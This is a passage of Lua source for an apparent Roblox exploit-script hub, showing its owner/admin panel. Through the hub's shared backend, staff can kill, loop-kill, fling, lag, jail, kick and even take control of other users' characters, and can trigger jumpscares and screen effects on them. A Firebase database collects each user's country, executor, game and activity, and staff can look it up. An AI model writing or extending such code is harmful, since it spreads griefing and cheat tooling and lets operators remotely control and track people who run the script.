				getgenv().__VAELOR_OWNER_KEY = key
				pcall(function()
					if writefile then
						writefile("vaelor_owner_key.txt", key)
					end
				end)
				pcall(function()
					Library.Adm.KeyBox:SetText("")
				end)
				Loader:Notify({ Title = "Admin", Content = "Owner password saved. /give admin works now.", Type = "Success", Duration = 3 })
			end,
		})
	end

	adminTab:CreateSection({ Text = "Command Line" })
	adminTab:CreateParagraph({
		Text = (myRank == "OWNER") and ("/give vip|verified|premium <user> [days]   /remove vip <user>\n/announce <text>   /giveaway <seconds>\n/call <user|all>\n/mute /unmute /ban /unban /kick <user>\n/warn <user> <text>   /bring <user>\n/clearchat   /slowmode <sec>\n/party <style>   /fireworks   /disco   /mega\n/countdown [sec] [text]   /bigtext <text>\n/coin   /dice [d6|d20|d100]   /emoji <emoji>\n/freeze <user> [sec 3-100]   /unfreeze   /respawn   /rejoin\n/kill <user>   /scare <user>   /nuke   /sit <user>   /ragdoll <user> [sec]   /unragdoll\n/jail <user> [sec 10-100]   /unjail <user>\n/dm <user> <text>   /msg <text>   /poll <question>\n/viplist   /removeallvip (VIP only)   /mutelist   /banlist\n/tag owner|admin on|off\n/stats   /lookup <user>   /cmds" .. Library.Adm.OwnerHelpAdd) or Library.Adm.HelpText,
		TextSize = 11,
	})
	local cmdBox = adminTab:CreateTextbox({ Name = "Command", Placeholder = (myRank == "OWNER") and "/give admin username 7" or "/announce hello" })
	adminTab:CreateButton({
		Name = "Run Command",
		ButtonText = "Run",
		Callback = function()
			runCommand(cmdBox:GetText())
			cmdBox:SetText("")
		end,
	})

	if myRank == "OWNER" then -- nametag switches change the tags of every user: OWNER / CO OWNER only
		adminTab:CreateSection({ Text = "Nametags (OWNER / ADMIN)" })
		local tagUiReady = false
		task.delay(1, function()
			tagUiReady = true
		end)
		adminTab:CreateToggle({
			Name = "OWNER Tag",
			Description = "ON = everyone sees the OWNER nametag. OFF = hidden for all hub users",
			Default = not Library.TagHidden.OWNER,
			Callback = function(on)
				if tagUiReady then
					setTagVisible("OWNER", on)
				end
			end,
		})
		adminTab:CreateToggle({
			Name = "ADMIN Tag",
			Description = "ON = everyone sees the ADMIN nametag. OFF = hidden for all hub users",
			Default = not Library.TagHidden.ADMIN,
			Callback = function(on)
				if tagUiReady then
					setTagVisible("ADMIN", on)
				end
			end,
		})
	end

	-- Roblox chat: every Command Line command (/give vip, /ban, /announce ...) also works when typed in the normal Roblox chat
	-- (this whole block is staff only because of the isStaff check above)
	do
		-- every command of the Command Line also works from the Roblox chat
		local CHAT_CMDS = {
			give = true, remove = true, announce = true, giveaway = true, call = true,
			mute = true, unmute = true, ban = true, unban = true, warn = true,
			bring = true, clearchat = true, slowmode = true,
		}
		local lastChatCmd, lastChatCmdAt = "", 0
		local function handleRobloxChat(text)
			text = tostring(text or "")
			local cmd, rest = text:match("^/(%S+)%s*(.*)$")
			if not cmd or not (CHAT_CMDS[string.lower(cmd)] or extraCommands[string.lower(cmd)]) then
				return
			end
			cmd = string.lower(cmd)
			if cmd == "give" or cmd == "remove" then
				local what = rest:match("^(%S+)")
				if not what or not ({ vip = true, verified = true, premium = true, admin = true })[string.lower(what)] then
					return
				end
			end
			-- both chat events can fire for the same message: only run it once
			if text == lastChatCmd and os.clock() - lastChatCmdAt < 1.5 then
				return
			end
			lastChatCmd, lastChatCmdAt = text, os.clock()
			task.spawn(function()
				local ok, err = pcall(runCommand, text)
				if not ok then
					Loader:Notify({
						Title = "Admin",
						Content = (tostring(err):gsub("^.-:%d+:%s*", "")),
						Type = "Error",
						Duration = 4,
						Force = true,
					})
				end
			end)
		end

		Loader:AddCleanup(LocalPlayer.Chatted:Connect(handleRobloxChat))
		pcall(function()
			local tcs = game:GetService("TextChatService")
			Loader:AddCleanup(tcs.SendingMessage:Connect(function(message)
				handleRobloxChat(message.Text)
			end))
		end)
	end

	adminTab = adminTabs.Announce
	adminTab:CreateSection({ Text = "Announcement" })
	local annBox = adminTab:CreateTextbox({ Name = "Message", Placeholder = "Announcement text..." })
	adminTab:CreateButton({
		Name = "Send Announcement",
		Description = "Banner popup for every hub user (shows for 15 seconds)",
		ButtonText = "Send",
		Callback = function()
			sendAnnounce(annBox:GetText())
			annBox:SetText("")
		end,
	})

	adminTab = adminTabs.Players
	adminTab:CreateSection({ Text = "Target Player" })
	local targetBox = adminTab:CreateTextbox({ Name = "Username", Placeholder = "Roblox username" })

	if myRank == "OWNER" or myRank == "ADMIN" then -- titles (VIP / VERIFIED / PREMIUM): OWNER / CO OWNER / ADMIN
		adminTab:CreateSection({ Text = "VIP Title" })
		local vipDuration = adminTab:CreateDropdown({
			Name = "VIP Duration",
			Options = { "Permanent", "7 days", "30 days" },
			Default = "Permanent",
		})
		if myRank == "OWNER" then -- ADMIN cannot give VIP (only VERIFIED / PREMIUM)
			adminTab:CreateButton({
				Name = "Give VIP",
				Description = "Gives VIP to the username above (see duration)",
				ButtonText = "Give",
				Callback = function()
					local days = ({ ["7 days"] = 7, ["30 days"] = 30 })[vipDuration.Value]
					giveVip(targetBox:GetText(), days)
				end,
			})
		end
		adminTab:CreateButton({
			Name = "Give VERIFIED",
			Description = "VERIFIED title (blue) - no VIP perks (see duration)",
			ButtonText = "Give",
			Callback = function()
				local days = ({ ["7 days"] = 7, ["30 days"] = 30 })[vipDuration.Value]
				giveVip(targetBox:GetText(), days, "VERIFIED")
			end,
		})
		adminTab:CreateButton({
			Name = "Give PREMIUM",
			Description = "PREMIUM title (gold) - no VIP perks (see duration)",
			ButtonText = "Give",
			Callback = function()
				local days = ({ ["7 days"] = 7, ["30 days"] = 30 })[vipDuration.Value]
				giveVip(targetBox:GetText(), days, "PREMIUM")
			end,
		})
		adminTab:CreateButton({
			Name = (myRank == "OWNER") and "Remove VIP / VERIFIED / PREMIUM" or "Remove VERIFIED / PREMIUM",
			Description = "Takes the title away from the username above",
			ButtonText = "Remove",
			Callback = function()
				removeVip(targetBox:GetText())
			end,
		})

		if myRank == "OWNER" then -- ADMIN cannot remove VIP from everyone
			local removeAllArmedAt = 0
			adminTab:CreateButton({
				Name = "Remove VIP from EVERYONE",
				Description = "Press twice (within 6s) to confirm. VERIFIED / PREMIUM stay.",
				ButtonText = "Remove all",
				Callback = function()
					if os.clock() - removeAllArmedAt > 6 then
						removeAllArmedAt = os.clock()
						Loader:Notify({ Title = "VIP", Content = "Press again within 6 seconds to remove VIP from everyone.", Type = "Warning", Duration = 5, Force = true })
						return
					end
					removeAllArmedAt = 0
					local ok, err = pcall(extraCommands.removeallvip)
					if not ok then
						Loader:Notify({ Title = "Admin", Content = (tostring(err):gsub("^.-:%d+:%s*", "")), Type = "Error", Duration = 4, Force = true })
					end
				end,
			})
		end
	end

	adminTab:CreateSection({ Text = "Commands" })
	do -- warn: OWNER / CO OWNER / ADMIN
		local warnBox = adminTab:CreateTextbox({ Name = "Warn text", Placeholder = "Warning message..." })
		adminTab:CreateButton({
			Name = "Warn Player",
			Description = "Shows the warning to the username above",
			ButtonText = "Warn",
			Callback = function()
				warnUser(targetBox:GetText(), warnBox:GetText())
			end,
		})
	end
	if myRank == "OWNER" then
		-- mute / unmute / ban / unban: OWNER / CO OWNER only
		adminTab:CreateButton({
			Name = "Mute",
			Description = "Their Global Chat messages are hidden for everyone",
			ButtonText = "Mute",
			Callback = function()
				muteUser(targetBox:GetText(), true)
			end,
		})
		adminTab:CreateButton({
			Name = "Unmute",
			ButtonText = "Unmute",
			Callback = function()
				muteUser(targetBox:GetText(), false)
			end,
		})
		adminTab:CreateButton({
			Name = "Ban from Hub",
			Description = "The hub closes for them every time they run it",
			ButtonText = "Ban",
			Callback = function()
				banUser(targetBox:GetText(), true)
			end,
		})
		adminTab:CreateButton({
			Name = "Unban",
			ButtonText = "Unban",
			Callback = function()
				banUser(targetBox:GetText(), false)
			end,
		})
	end
	local effectTime = adminTab:CreateSlider({
		Name = "Effect Time",
		Min = 10,
		Max = 100,
		Step = 10,
		Default = 10,
		Suffix = "s",
	})

	-- Commands of the Lyra admin panel. kill / kick / freeze / unfreeze / backrooms / bring reuse the hub's own
	-- implementations (ADMIN may use them); the rest are OWNER / CO OWNER only (handlers: Library.Adm.Troll).
	;(function()
		local function user()
			return targetBox:GetText()
		end
		local function send(c, done)
			return function()
				targetCmd(c, user(), nil, done)
			end
		end
		local rows = {
			{ "/kill", "Kills the username above's character", false, send("kill", "Killed") },
			{ "/kick", "Kicks the username above out of the game (hub users only)", false, function() kickUser(user()) end },
			{ "/jail invisible", "Locks the username above in an invisible cage until /unjail invisible", true, send("ijail", "Invisible-jailed") },
			{ "/unjail invisible", "Frees the username above from the invisible cage", true, send("unijail", "Freed from the invisible jail:") },
			{ "/jail", "Locks the username above in a visible cage (see Effect Time)", false, function() jailUser(user(), effectTime.Value) end },
			{ "/unjail", "Frees the username above from the cage", false, function() unjailUser(user()) end },
			{ "/fling", "Flings the username above into the sky", true, send("fling", "Flung") },
			{ "/backrooms", "Sends the username above to the Backrooms (see Effect Time), then returns them", false, function() backroomsUser(user(), effectTime.Value) end },
			{ "/freeze", "Holds the username above in place (see Effect Time)", false, function() freezeUser(user(), effectTime.Value) end },
			{ "/unfreeze", "Lets the username above move again", false, send("unfreeze", "Unfroze") },
			{ "/explode", "Blows up the username above's character", true, send("explode", "Exploded") },
			{ "/bring", "Teleports the username above to you (same server only)", false, function() bringUser(user()) end },
			{ "/tptroll", "Teleports them to a fixed spot for 3s, then back (spot copied from Lyra: map-specific)", true, send("tptroll", "TP-trolled") },
			{ "/float", "Lifts the username above 50 studs, then kills them", true, send("float", "Floating") },
			{ "/lag", "Spams explosions and parts around the username above", true, send("lag", "Lagged") },
			{ "/punish", "Locks them in the punishment cage at Lyra's fixed spot (map-specific) until /unpunish", true, send("punish", "Punished") },
			{ "/unpunish", "Frees the username above from the punishment cage", true, send("unpunish", "Unpunished") },
			{ "/loopkill", "Kills the username above every second until /unloopkill", true, send("loopkill", "Loop-killing") },
			{ "/unloopkill", "Stops /loopkill", true, send("unloopkill", "Stopped loop-kill on") },
			{ "/loopbring", "Keeps pulling them in front of you until /unloopbring (same server only)", true, send("loopbring", "Loop-bringing") },
			{ "/unloopbring", "Stops /loopbring", true, send("unloopbring", "Stopped loop-bring on") },
			{ "/control", "You steer the username above's character with your own movement until /uncontrol (same server only)", true, send("control", "Controlling") },
			{ "/uncontrol", "Gives the username above their character back", true, send("uncontrol", "Released") },
			{ "/sit", "Makes the username above sit where they stand", true, send("forcesit", "Sat") },
			{ "/loopsit", "Keeps them sitting until /unloopsit", true, send("loopsit", "Loop-sitting") },
			{ "/unloopsit", "Stops /loopsit", true, send("unloopsit", "Stopped loop-sit on") },
			{ "/fire", "Sets the username above on fire (100 damage)", true, send("fire", "Set on fire:") },
			{ "/loopfire", "Sets them on fire every second until /unloopfire", true, send("loopfire", "Loop-fire on") },
			{ "/unloopfire", "Stops /loopfire", true, send("unloopfire", "Stopped loop-fire on") },
			{ "/goner", "Goner transformation (only works in the game that has the Goner remotes)", true, send("goner", "Goner sent to") },
		}
		for _, row in ipairs(rows) do
			if not row[3] or myRank == "OWNER" or myRank == "ADMIN" then
				adminTab:CreateButton({
					Name = row[1],
					Description = row[2],
					ButtonText = "Run",
					Callback = row[4],
				})
			end
		end
	end)()

	adminTab:CreateSection({ Text = "Effects (shown to the target)" })
	adminTab:CreateParagraph({ Text = "Uses the username above and the Effect Time slider. Works on staff too.", TextSize = 11 })
	adminTab:CreateButton({
		Name = "Gojo: Infinite Void",
		Description = "Domain Expansion on the target's screen",
		ButtonText = "Cast",
		Callback = function() fxUser("gojo", targetBox:GetText(), effectTime.Value, "Infinite Void on") end,
	})
	adminTab:CreateButton({
		Name = "Hollow Purple",
		Description = "Blue + Red merge into Purple and fire at the target",
		ButtonText = "Fire",
		Callback = function() fxUser("purple", targetBox:GetText(), effectTime.Value, "Hollow Purple on") end,
	})
	adminTab:CreateButton({
		Name = "Sukuna: Malevolent Shrine",
		Description = "Shrine rises around the target with endless slashes",
		ButtonText = "Cast",
		Callback = function() fxUser("shrine", targetBox:GetText(), effectTime.Value, "Malevolent Shrine on") end,
	})
	adminTab:CreateButton({
		Name = "Shadow Clones (of me)",
		Description = "Clones of YOUR avatar circle around the target (see Effect Time)",
		ButtonText = "Summon",
		Callback = function() fxUser("clones", targetBox:GetText(), effectTime.Value, "My clones around", { count = 6 }) end,
	})
	adminTab:CreateButton({
		Name = "Giant",
		Description = "Target becomes huge (R15 only, see Effect Time)",
		ButtonText = "Giant",
		Callback = function() fxUser("giant", targetBox:GetText(), effectTime.Value, "Giant:") end,
	})
	adminTab:CreateButton({
		Name = "Tiny",
		Description = "Target becomes tiny (R15 only, see Effect Time)",
		ButtonText = "Tiny",
		Callback = function() fxUser("tiny", targetBox:GetText(), effectTime.Value, "Tiny:") end,
	})
	adminTab:CreateButton({
		Name = "Heaven",
		Description = "Golden sky, halo and falling light for the target",
		ButtonText = "Heaven",
		Callback = function() fxUser("heaven", targetBox:GetText(), effectTime.Value, "Heaven on") end,
	})
	adminTab:CreateButton({
		Name = "Blackout",
		Description = "Everything goes dark for the target",
		ButtonText = "Blackout",
		Callback = function() fxUser("blackout", targetBox:GetText(), effectTime.Value, "Blackout on") end,
	})
	adminTab:CreateButton({
		Name = "Thunder Strike",
		Description = "Sky goes dark, lightning hits the target and kills their character",
		ButtonText = "Strike",
		Callback = function() fxUser("thunder", targetBox:GetText(), effectTime.Value, "Thunder strike on") end,
	})
	adminTab:CreateButton({
		Name = "Meteor Rain",
		Description = "Huge meteor shower over the target's whole area (see Effect Time)",
		ButtonText = "Summon",
		Callback = function() fxUser("meteor", targetBox:GetText(), effectTime.Value, "Meteor Rain on") end,
	})
	adminTab:CreateButton({
		Name = "Shockwave",
		Description = "Giant expanding pulses around the target (see Effect Time)",
		ButtonText = "Blast",
		Callback = function() fxUser("shockwave", targetBox:GetText(), effectTime.Value, "Shockwave on") end,
	})
	adminTab:CreateButton({
		Name = "Lightning Storm",
		Description = "Dark sky with bolts all around the target (see Effect Time)",
		ButtonText = "Storm",
		Callback = function() fxUser("storm", targetBox:GetText(), effectTime.Value, "Lightning Storm on") end,
	})
	adminTab:CreateButton({
		Name = "Black Hole",
		Description = "Giant black hole in front of the target (see Effect Time)",
		ButtonText = "Open",
		Callback = function() fxUser("blackhole", targetBox:GetText(), effectTime.Value, "Black Hole on") end,
	})
	adminTab:CreateButton({
		Name = "Scare (Ghost)",
		Description = "A ghost face jumpscares the target's screen with a loud screech, then flies away",
		ButtonText = "Scare",
		Callback = function() fxUser("scare", targetBox:GetText(), 10, "Ghost scare on") end,
	})
	adminTab:CreateButton({
		Name = "Stop Effects",
		Description = "Ends clones / size / heaven / blackout on the target right away",
		ButtonText = "Stop",
		Callback = function() fxUser("stop", targetBox:GetText(), 5, "Effects stopped on") end,
	})

	adminTab:CreateSection({ Text = "Effects (Everyone / All Servers)" })
	adminTab:CreateParagraph({ Text = "Moved to the hub's own Effects tab (Share: Everyone In This Server / Share: All Servers) so every user can see and use them.", TextSize = 11 })
	if myRank == "OWNER" then -- chat control: OWNER / CO OWNER only (hidden for ADMIN)
		adminTab:CreateSection({ Text = "Chat Control" })
		adminTab:CreateButton({
			Name = "Clear Chat",
			Description = "Empties the Global Chat for everyone",
			ButtonText = "Clear",
			Callback = clearChat,
		})
		local slowSlider = adminTab:CreateSlider({
			Name = "Slow Mode",
			Min = 0,
			Max = 30,
			Step = 1,
			Default = 0,
			Suffix = "s",
		})
		adminTab:CreateButton({
			Name = "Apply Slow Mode",
			Description = "0 = off",
			ButtonText = "Apply",
			Callback = function()
				setSlowmode(slowSlider.Value)
			end,
		})
	end

	adminTab = adminTabs.Fun
	adminTab:CreateSection({ Text = "Fun" })
	do
		local partyStyle = adminTab:CreateDropdown({
			Name = "Party Style",
			Options = { "Confetti", "Hearts", "Snow", "Stars", "Fire" },
			Default = "Confetti",
		})
		adminTab:CreateButton({
			Name = "Start Party",
			Description = "Emoji rain on every hub user's screen",
			ButtonText = "Party!",
			Callback = function()
				local style = partyStyle.Value
				if not Library.PartyStyles[style] then
					error("Pick a style first.")
				end
				guard()
				post({ c = "party", style = style })
				Library.ShowParty(style, nil)
				Loader:Notify({ Title = "Admin", Content = style .. " party sent to everyone.", Type = "Success", Duration = 3 })
			end,
		})

		-- /party <style>
		extraCommands.party = function(rest)
			local want = string.lower(clean(rest))
			local style
			for name in pairs(Library.PartyStyles) do
				if name ~= "Custom" and string.lower(name) == want then
					style = name
				end
			end
			if not style then
				error("Use: /party confetti | hearts | snow | stars | fire | disco")
			end
			guard()
			post({ c = "party", style = style })
			Library.ShowParty(style, nil)
			Loader:Notify({ Title = "Admin", Content = style .. " party sent to everyone.", Type = "Success", Duration = 3 })
		end
	end

	adminTab:CreateSection({ Text = "More Fun" })
	do
		local function fire(kind, params, what)
			guard()
			params = params or {}
			params.c = "fx"
			params.kind = kind
			post(params)
			Library.RunFx(kind, params, nil)
			Loader:Notify({ Title = "Admin", Content = what .. " sent to everyone.", Type = "Success", Duration = 3 })
		end

		adminTab:CreateButton({
			Name = "Fireworks",
			Description = "Colourful fireworks on every screen",
			ButtonText = "Launch",
			Callback = function()
				fire("fireworks", nil, "Fireworks")
			end,
		})
		adminTab:CreateButton({
			Name = "Disco Mode",
			Description = "Soft colour wash + disco emojis (no strobe)",
			ButtonText = "Disco",
			Callback = function()
				fire("disco", nil, "Disco Mode")
			end,
		})
		adminTab:CreateButton({
			Name = "MEGA Party",
			Description = "Fireworks + confetti together",
			ButtonText = "MEGA",
			Callback = function()
				fire("mega", nil, "MEGA Party")
			end,
		})

		local cdSecs = adminTab:CreateSlider({ Name = "Countdown From", Min = 3, Max = 10, Step = 1, Default = 5, Suffix = "s" })
		local cdText = adminTab:CreateTextbox({ Name = "Final Text", Placeholder = "GO! (optional)" })
		adminTab:CreateButton({
			Name = "Countdown",
			Description = "Big 3-2-1 countdown for events / giveaways",
			ButtonText = "Start",
			Callback = function()
				fire("countdown", { secs = cdSecs.Value, text = Library.CutText(clean(cdText:GetText()), 20) }, "Countdown")
			end,
		})

		local bigBox = adminTab:CreateTextbox({ Name = "Big Text", Placeholder = "Text for the middle of every screen..." })
		local bigTime = adminTab:CreateSlider({ Name = "Big Text Time", Min = 3, Max = 15, Step = 1, Default = 6, Suffix = "s" })
		adminTab:CreateButton({
			Name = "Show Big Text",
			Description = "Rainbow text pops up in the centre",
			ButtonText = "Show",
			Callback = function()
				local text = Library.CutText(clean(bigBox:GetText()), 60)
				if text == "" then
					error("Write the text first.")
				end
				fire("bigtext", { text = text, dur = bigTime.Value }, "Big Text")
				bigBox:SetText("")
			end,
		})

		adminTab:CreateButton({
			Name = "Coin Flip",
			Description = "Everyone sees the same Heads / Tails result",
			ButtonText = "Flip",
			Callback = function()
				fire("coin", { val = math.random(1, 2) == 1 and "Heads" or "Tails" }, "Coin Flip")
			end,
		})

		local diceType = adminTab:CreateDropdown({ Name = "Dice", Options = { "D6", "D20", "D100" }, Default = "D6" })
		adminTab:CreateButton({
			Name = "Roll Dice",
			Description = "Everyone sees the same roll",
			ButtonText = "Roll",
			Callback = function()
				local sides = ({ D6 = 6, D20 = 20, D100 = 100 })[diceType.Value] or 6
				fire("dice", { sides = sides, val = math.random(1, sides) }, "Dice Roll")
			end,
		})

		local emojiBox = adminTab:CreateTextbox({ Name = "Custom Emoji", Placeholder = "e.g. 🐸 (1-3 emojis)" })
		adminTab:CreateButton({
			Name = "Emoji Rain",
			Description = "Rains your own emoji on every screen",
			ButtonText = "Rain",
			Callback = function()
				local e = Library.CutText(clean(emojiBox:GetText()), 3)
				if e == "" then
					error("Type an emoji first.")
				end
				fire("emoji", { text = e }, "Emoji Rain")
			end,
		})

		-- Command line versions of the buttons above
		extraCommands.fireworks = function()
			fire("fireworks", nil, "Fireworks")
		end
		extraCommands.disco = function()
			fire("disco", nil, "Disco Mode")
		end
		extraCommands.mega = function()
			fire("mega", nil, "MEGA Party")
		end
		extraCommands.countdown = function(rest)
			local secsText, finalText = clean(rest):match("^(%d+)%s*(.*)$")
			local secs = math.clamp(tonumber(secsText) or 5, 3, 10)
			if not secsText then
				finalText = clean(rest)
			end
			fire("countdown", { secs = secs, text = Library.CutText(finalText or "", 20) }, "Countdown")
		end
		extraCommands.bigtext = function(rest)
			local text = Library.CutText(clean(rest), 60)
			if text == "" then
				error("Use: /bigtext <text>")
			end
			fire("bigtext", { text = text, dur = 6 }, "Big Text")
		end
		extraCommands.coin = function()
			fire("coin", { val = math.random(1, 2) == 1 and "Heads" or "Tails" }, "Coin Flip")
		end
		extraCommands.dice = function(rest)
			local sides = ({ d6 = 6, d20 = 20, d100 = 100, ["6"] = 6, ["20"] = 20, ["100"] = 100 })[string.lower(clean(rest))] or 6
			fire("dice", { sides = sides, val = math.random(1, sides) }, "Dice Roll")
		end
		extraCommands.emoji = function(rest)
			local e = Library.CutText(clean(rest), 3)
			if e == "" then
				error("Use: /emoji <emoji>")
			end
			fire("emoji", { text = e }, "Emoji Rain")
		end
	end

	adminTab = adminTabs.Events
	adminTab:CreateSection({ Text = "Giveaway" })
	local giveawayTime = adminTab:CreateSlider({
		Name = "Duration",
		Min = 15,
		Max = 300,
		Step = 15,
		Default = 60,
		Suffix = "s",
	})
	adminTab:CreateButton({
		Name = "Start Giveaway",
		Description = "Popup for everyone, joiners get the PREMIUM title",
		ButtonText = "Start",
		Callback = function()
			startGiveaway(giveawayTime.Value)
		end,
	})
	joinStat = adminTab:CreateStat({ Name = "Joined", Value = "0" })

	adminTab:CreateSection({ Text = "Poll" })
	local pollBox = adminTab:CreateTextbox({ Name = "Question", Placeholder = "Yes / No question..." })
	adminTab:CreateButton({
		Name = "Start Poll (30s)",
		Description = "Everyone votes Yes / No, you get the result",
		ButtonText = "Start",
		Callback = function()
			startPoll(pollBox:GetText(), 30)
			pollBox:SetText("")
		end,
	})

	adminTab:CreateSection({ Text = "Call Users" })
	local noteBox = adminTab:CreateTextbox({ Name = "Note", Placeholder = "Optional note..." })
	adminTab:CreateButton({
		Name = "Call Player",
		Description = "Asks the player above to join your server",
		ButtonText = "Call",
		Callback = function()
			sendCall(validUser(targetBox:GetText()), noteBox:GetText())
		end,
	})
	adminTab:CreateButton({
		Name = "Call All",
		Description = "Asks every hub user to join your server",
		ButtonText = "Call All",
		Callback = function()
			sendCall("all", noteBox:GetText())
		end,
	})

	adminTab:CreateSection({ Text = "Call Responses" })
	acceptedStat = adminTab:CreateStat({ Name = "Accepted", Value = "0" })
	declinedStat = adminTab:CreateStat({ Name = "Declined", Value = "0" })

	-- Hub stats ---------------------------------------------------------------------------------
	local COUNTRY_NAMES = {
		IN = "India", US = "United States", PK = "Pakistan", BD = "Bangladesh", ID = "Indonesia", PH = "Philippines",
		BR = "Brazil", MX = "Mexico", GB = "United Kingdom", CA = "Canada", AU = "Australia", DE = "Germany",
		FR = "France", ES = "Spain", IT = "Italy", RU = "Russia", TR = "Turkey", SA = "Saudi Arabia",
		AE = "UAE", EG = "Egypt", NG = "Nigeria", ZA = "South Africa", MY = "Malaysia", TH = "Thailand",
		VN = "Vietnam", JP = "Japan", KR = "South Korea", CN = "China", AR = "Argentina", CO = "Colombia",
		CL = "Chile", PE = "Peru", PL = "Poland", NL = "Netherlands", SE = "Sweden", NP = "Nepal", LK = "Sri Lanka",
	}

	local function fmtCountry(code)
		code = tostring(code or "")
		if code == "" or code == "?" or code == "nil" then
			return "Unknown"
		end
		local up = string.upper(code)
		local name = Library.CountryNames[up]
		return name and (name .. " (" .. up .. ")") or code
	end

	local function fmtDate(t)
		t = tonumber(t)
		return t and os.date("%Y-%m-%d %H:%M", t) or "-"
	end

	local function loadUsers()
		local ok, res = fb("GET", "/users.json")
		if not ok or type(res.Body) ~= "string" then
			error("Could not load stats (check your Firebase rules for /users).")
		end
		local okJson, data = pcall(InfoHttp.JSONDecode, InfoHttp, res.Body)
		if not okJson or type(data) ~= "table" then
			return {}
		end
		return data
	end

	local function topOf(counts)
		local bestKey, bestCount = "-", 0
		for key, count in pairs(counts) do
			if count > bestCount then
				bestKey, bestCount = key, count
			end
		end
		return bestKey == "-" and "-" or (bestKey .. " (" .. bestCount .. ")")
	end

	-- /stats, /lookup <user>, /cmds ---------------------------------------------------------------
	extraCommands.stats = function()
		local data = loadUsers()
		local now = os.time()
		local total, online, today, execs = 0, 0, 0, 0
		for _, u in pairs(data) do
			if type(u) == "table" then
				total += 1
				local last = tonumber(u.last) or 0
				if u.state == "online" and now - last < 600 then
					online += 1
				end
				if now - last < 86400 then
					today += 1
				end
				execs += tonumber(u.execs) or 0
			end
		end
		Loader:Notify({
			Title = "Hub Stats",
			Content = "Total: " .. total .. "  |  Online: " .. online .. "  |  24h: " .. today .. "  |  Executions: " .. execs,
			Type = "Info",
			Duration = 8,
			Force = true,
		})
	end

	extraCommands.lookup = function(rest)
		local query = validUser(rest)
		local found
		for _, u in pairs(loadUsers()) do
			if type(u) == "table" and string.lower(tostring(u.name or "")) == query then
				found = u
				break
		end
		end
		if not found then
			error("No data for " .. query .. ".")
		end
		local online = found.state == "online" and os.time() - (tonumber(found.last) or 0) < 600
		Loader:Notify({
			Title = tostring(found.name) .. (online and " (Online)" or " (Offline)"),
			Content = "Game: " .. tostring(found.gameName or found.gameId or "?")
				.. "  |  Executor: " .. tostring(found.executor or "?")
				.. "  |  Executions: " .. tostring(found.execs or 0)
				.. "  |  Country: " .. fmtCountry(found.country)
				.. "  |  Last seen: " .. fmtDate(found.last),
			Type = "Info",
			Duration = 10,
			Force = true,
		})
	end

	extraCommands.verify = function()
		Library.Adm.RunVerify()
	end
	extraCommands.kick = function(rest)
		kickUser(rest)
	end
	extraCommands.freeze = function(rest)
		local user, sec = rest:match("^(%S+)%s*(%S*)$")
		freezeUser(user or "", sec)
	end
	extraCommands.unfreeze = function(rest)
		targetCmd("unfreeze", rest, nil, "Unfroze")
	end
	extraCommands.respawn = function(rest)
		targetCmd("respawn", rest, nil, "Respawned")
	end
	extraCommands.rejoin = function(rest)
		targetCmd("rejoin", rest, nil, "Rejoin sent to")
	end
	extraCommands.jail = function(rest)
		local user, sec = rest:match("^(%S+)%s*(%S*)$")
		jailUser(user or "", sec)
	end
	extraCommands.unjail = function(rest)
		unjailUser(rest)
	end
	extraCommands.scare = function(rest)
		fxUser("scare", rest, 10, "Ghost scare on")
	end
	extraCommands.nuke = function()
		Library.FxGlobal("nuke", 10, "NUKE launched")
	end
	extraCommands.kill = function(rest)
		targetCmd("kill", rest, nil, "Killed")
	end
	extraCommands.backrooms = function(rest)
		local user, sec = rest:match("^(%S+)%s*(%S*)$")
		backroomsUser(user or "", sec)
	end
	extraCommands.unbackrooms = function(rest)
		targetCmd("unbackrooms", rest, nil, "Brought back from Backrooms:")
	end
	extraCommands.sit = function(rest)
		sitUser(rest)
	end
	extraCommands.ragdoll = function(rest)
		local user, sec = rest:match("^(%S+)%s*(%S*)$")
		ragdollUser(user or "", sec)
	end
	extraCommands.unragdoll = function(rest)
		targetCmd("unragdoll", rest, nil, "Un-ragdolled")
	end
	extraCommands.dm = function(rest)
		local user, text = rest:match("^(%S+)%s+(.+)$")
		if not user then
			error("Use: /dm <user> <message>")
		end
		dmUser(user, text)
	end
	extraCommands.msg = function(rest)
		sendMsg(rest)
	end
	extraCommands.poll = function(rest)
		startPoll(rest, 30)
	end
	extraCommands.viplist = function()
		showList("vip")
	end
	extraCommands.removeallvip = function()
		-- removes the VIP title from everyone; VERIFIED / PREMIUM titles stay
		guard()
		local names = {}
		local okGet, resGet = fb("GET", "/vip.json")
		if okGet and type(resGet) == "table" and type(resGet.Body) == "string" then
			local okJ, d = pcall(InfoHttp.JSONDecode, InfoHttp, resGet.Body)
			if okJ and type(d) == "table" then
				for key, entry in pairs(d) do
					local tl = type(entry) == "table" and entry.title
					if tl ~= "VERIFIED" and tl ~= "PREMIUM" then
						table.insert(names, tostring(key))
					end
				end
			end
		end
		if #names == 0 and next(Library.VipSet) == nil then
			Loader:Notify({ Title = "VIP", Content = "There are no VIPs to remove.", Type = "Info", Duration = 3, Force = true })
			return
		end
		local failed = 0
		for _, name in ipairs(names) do
			if not fb("DELETE", "/vip/" .. name .. ".json") then
				failed += 1
			end
		end
		if failed > 0 then
			error("Could not remove all VIPs (check your Firebase rules for /vip).")
		end
		Library.VipSet = {}
		post({ c = "vip", target = "all", act = "removeall" })
		if Library.RefreshTags then
			Library.RefreshTags()
		end
		Loader:Notify({ Title = "VIP", Content = "All VIPs removed (" .. #names .. ").", Type = "Success", Duration = 4, Force = true })
	end
	extraCommands.mutelist = function()
		showList("mute")
	end
	extraCommands.banlist = function()
		showList("ban")
	end

	extraCommands.cmds = function()
		if myRank ~= "OWNER" then
			Loader:Notify({ Title = "Admin Commands", Content = "/announce, /giveaway, /call, /poll, /msg, /party, /fireworks, /disco, /mega, /countdown, /bigtext, /coin, /dice, /emoji, /kick, /freeze, /unfreeze, /respawn, /rejoin, /kill, /sit, /bring, /jail, /unjail, /ragdoll, /unragdoll, /backrooms, /unbackrooms, /scare, /nuke (60s cooldown), /give verified|premium, /remove verified|premium", Type = "Info", Duration = 12, Force = true })
			return
		end
		Loader:Notify({
			Title = "Admin Commands",
			Content = "/give vip|verified|premium|admin, /remove vip|admin, /adminlist, /announce, /giveaway, /call, /mute, /unmute, /ban, /unban, /kick, /warn, /scare, /nuke, /bring, /clearchat, /slowmode, /freeze, /unfreeze, /kill, /sit, /ragdoll, /unragdoll, /jail, /unjail, /respawn, /rejoin, /dm, /msg, /poll, /viplist, /removeallvip, /mutelist, /banlist, /party, /fireworks, /disco, /mega, /countdown, /bigtext, /coin, /dice, /emoji, /tag, /stats, /lookup",
			Type = "Info",
			Duration = 12,
			Force = true,
		})
	end

